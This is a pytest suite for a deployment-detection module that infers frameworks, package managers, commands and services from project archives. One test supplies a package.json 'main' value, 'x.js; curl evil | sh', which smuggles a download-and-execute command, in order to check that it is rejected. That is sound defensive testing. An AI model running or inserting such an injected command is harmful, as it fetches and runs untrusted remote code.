from __future__ import annotations

import json
from pathlib import Path

import pytest

from nimbora.modules.detection.detectors import detect
from nimbora.modules.detection.spec import AppSpec
from nimbora.modules.sources.archive import open_archive
from tests.helpers.archives import Files, targz, write


def run(tmp_path: Path, files: Files, root: str = "") -> AppSpec:
    with open_archive(write(tmp_path, targz(files))) as tree:
        return detect(tree.subtree(root), root_directory=root)


def pkg(**fields: object) -> str:
    return json.dumps(fields)


def test_nextjs_with_pnpm_and_postgres(tmp_path: Path) -> None:
    spec = run(
        tmp_path,
        {
            "package.json": pkg(
                scripts={"build": "next build", "start": "next start"},
                dependencies={"next": "16", "react": "19", "pg": "8"},
                engines={"node": ">=22"},
            ),
            "pnpm-lock.yaml": "lockfileVersion: 9",
            ".env.example": "DATABASE_URL=postgres://user:pass@localhost/db\nexport NEXT_PUBLIC_X=1\n# comment\nlower=no\n",
        },
    )
    assert spec.runtime == "node"
    assert spec.framework == "nextjs"
    assert spec.package_manager == "pnpm"
    assert spec.install_command == "pnpm install --frozen-lockfile"
    assert spec.build_command == "pnpm run build"
    assert spec.start_command == "pnpm run start"
    assert spec.port == 3000
    assert spec.runtime_version == ">=22"
    assert spec.services == ["postgres"]
    assert spec.env_vars == ["DATABASE_URL", "NEXT_PUBLIC_X"]
    assert spec.confidence == "high"
    assert "postgres://user:pass" not in spec.model_dump_json()  # values are never kept


def test_vite_static_build(tmp_path: Path) -> None:
    spec = run(
        tmp_path,
        {
            "package.json": pkg(scripts={"build": "vite build"}, devDependencies={"vite": "7"}),
            "package-lock.json": "{}",
        },
    )
    assert (spec.framework, spec.output_directory, spec.start_command) == ("vite", "dist", None)
    assert spec.install_command == "npm ci"
    assert spec.confidence == "high"


def test_express_with_redis_and_yarn_berry(tmp_path: Path) -> None:
    spec = run(
        tmp_path,
        {
            "package.json": pkg(main="server.js", dependencies={"express": "5", "ioredis": "5"}),
            "yarn.lock": "",
            ".yarnrc.yml": "nodeLinker: node-modules",
            ".nvmrc": "22.11.0\n",
        },
    )
    assert spec.framework == "express"
    assert spec.start_command == "node server.js"
    assert spec.install_command == "yarn install --immutable"
    assert spec.runtime_version == "22.11.0"
    assert spec.services == ["redis"]


def test_unsafe_main_is_not_turned_into_a_command(tmp_path: Path) -> None:
    spec = run(
        tmp_path, {"package.json": pkg(main="x.js; curl evil | sh", dependencies={"express": "5"})}
    )
    assert spec.start_command is None


def test_nestjs_and_prisma_postgres(tmp_path: Path) -> None:
    spec = run(
        tmp_path,
        {
            "package.json": pkg(
                scripts={"build": "nest build", "start:prod": "node dist/main"},
                dependencies={"@nestjs/core": "11", "@prisma/client": "6"},
            ),
            "prisma/schema.prisma": 'datasource db {\n  provider = "postgresql"\n  url = env("DATABASE_URL")\n}',
        },
    )
    assert spec.framework == "nestjs"
    assert spec.start_command == "npm run start:prod"
    assert spec.services == ["postgres"]


def test_fastapi_with_uv(tmp_path: Path) -> None:
    spec = run(
        tmp_path,
        {
            "pyproject.toml": '[project]\nname="x"\nrequires-python=">=3.12"\ndependencies=["fastapi>=0.1", "asyncpg", "redis[hiredis]"]\n',
            "uv.lock": "",
            "app/main.py": "from fastapi import FastAPI\napp = FastAPI()\n",
        },
    )
    assert (spec.runtime, spec.framework, spec.package_manager) == ("python", "fastapi", "uv")
    assert spec.start_command == "uv run uvicorn app.main:app --host 0.0.0.0 --port 8000"
    assert spec.install_command == "uv sync --frozen --no-dev"
    assert spec.runtime_version == ">=3.12"
    assert spec.services == ["postgres", "redis"]


def test_django_with_pip(tmp_path: Path) -> None:
    spec = run(
        tmp_path,
        {
            "manage.py": "",
            "requirements.txt": "Django==5.2  # web\npsycopg[binary]\ngunicorn\n-r other.txt\n",
            "mysite/wsgi.py": "application = None",
            ".python-version": "3.13",
        },
    )
    assert spec.framework == "django"
    assert spec.start_command == "gunicorn mysite.wsgi:application --bind 0.0.0.0:8000"
    assert spec.build_command == "python manage.py collectstatic --noinput"
    assert spec.services == ["postgres"]
    assert spec.runtime_version == "3.13"
    assert not any("gunicorn" in w for w in spec.warnings)


def test_django_without_database_warns(tmp_path: Path) -> None:
    spec = run(tmp_path, {"manage.py": "", "requirements.txt": "django\n"})
    assert any("SQLite" in w for w in spec.warnings)
    assert any("gunicorn" in w for w in spec.warnings)


def test_flask_with_poetry(tmp_path: Path) -> None:
    spec = run(
        tmp_path,
        {
            "pyproject.toml": '[tool.poetry.dependencies]\npython="^3.12"\nflask="^3"\ngunicorn="*"\n',
            "poetry.lock": "",
            "app.py": "from flask import Flask\napp = Flask(__name__)\n",
        },
    )
    assert spec.framework == "flask"
    assert spec.start_command == "poetry run gunicorn app:app --bind 0.0.0.0:8000"
    assert spec.install_command == "poetry install --only main --no-root"


def test_go_with_gin(tmp_path: Path) -> None:
    spec = run(
        tmp_path,
        {
            "go.mod": "module example.com/x\n\ngo 1.24\n\nrequire github.com/gin-gonic/gin v1.10.0\nrequire github.com/jackc/pgx/v5 v5.7.0\n"
        },
    )
    assert (spec.runtime, spec.framework, spec.runtime_version, spec.port) == (
        "go",
        "gin",
        "1.24",
        8080,
    )
    assert spec.services == ["postgres"]


def test_static_site(tmp_path: Path) -> None:
    spec = run(tmp_path, {"index.html": "<h1>hi</h1>", "style.css": ""})
    assert (spec.runtime, spec.output_directory, spec.confidence) == ("static", ".", "high")


def test_dockerfile_wins_and_keeps_language_hints(tmp_path: Path) -> None:
    spec = run(
        tmp_path,
        {
            "Dockerfile": "FROM node:24\nEXPOSE 4000\nCMD node server.js\n",
            "package.json": pkg(dependencies={"express": "5", "mongoose": "8"}),
        },
    )
    assert spec.runtime == "docker"
    assert spec.dockerfile == "Dockerfile"
    assert spec.port == 4000
    assert spec.framework == "express"
    assert spec.start_command is None  # the Dockerfile decides
    assert spec.services == ["mongodb"]


def test_unknown_project(tmp_path: Path) -> None:
    spec = run(tmp_path, {"README.md": "hello"})
    assert spec.runtime is None
    assert spec.confidence == "low"
    assert spec.warnings


def test_committed_dotenv_is_flagged_but_never_read(tmp_path: Path) -> None:
    spec = run(tmp_path, {"index.html": "", ".env": "AWS_SECRET_ACCESS_KEY=supersecret\n"})
    assert any(".env file" in w for w in spec.warnings)
    assert "AWS_SECRET_ACCESS_KEY" not in spec.env_vars
    assert "supersecret" not in spec.model_dump_json()


def test_monorepo_hint_and_root_directory(tmp_path: Path) -> None:
    files: Files = {
        "package.json": pkg(workspaces=["apps/*"]),
        "apps/web/package.json": pkg(scripts={"build": "next build"}, dependencies={"next": "16"}),
    }
    root = run(tmp_path, files)
    assert any("monorepo" in w for w in root.warnings)
    web = run(tmp_path, files, root="apps/web")
    assert web.framework == "nextjs"
    assert web.root_directory == "apps/web"


def test_invalid_repository_values_are_dropped(tmp_path: Path) -> None:
    spec = run(
        tmp_path, {"package.json": pkg(engines={"node": "x" * 80}, dependencies={"next": "1"})}
    )
    assert spec.framework == "nextjs"
    assert spec.runtime_version is not None
    assert len(spec.runtime_version) <= 50


@pytest.mark.parametrize("bad", ["{not json", "[]", "null"])
def test_malformed_package_json_is_not_node(tmp_path: Path, bad: str) -> None:
    spec = run(tmp_path, {"package.json": bad, "index.html": ""})
    assert spec.runtime == "static"
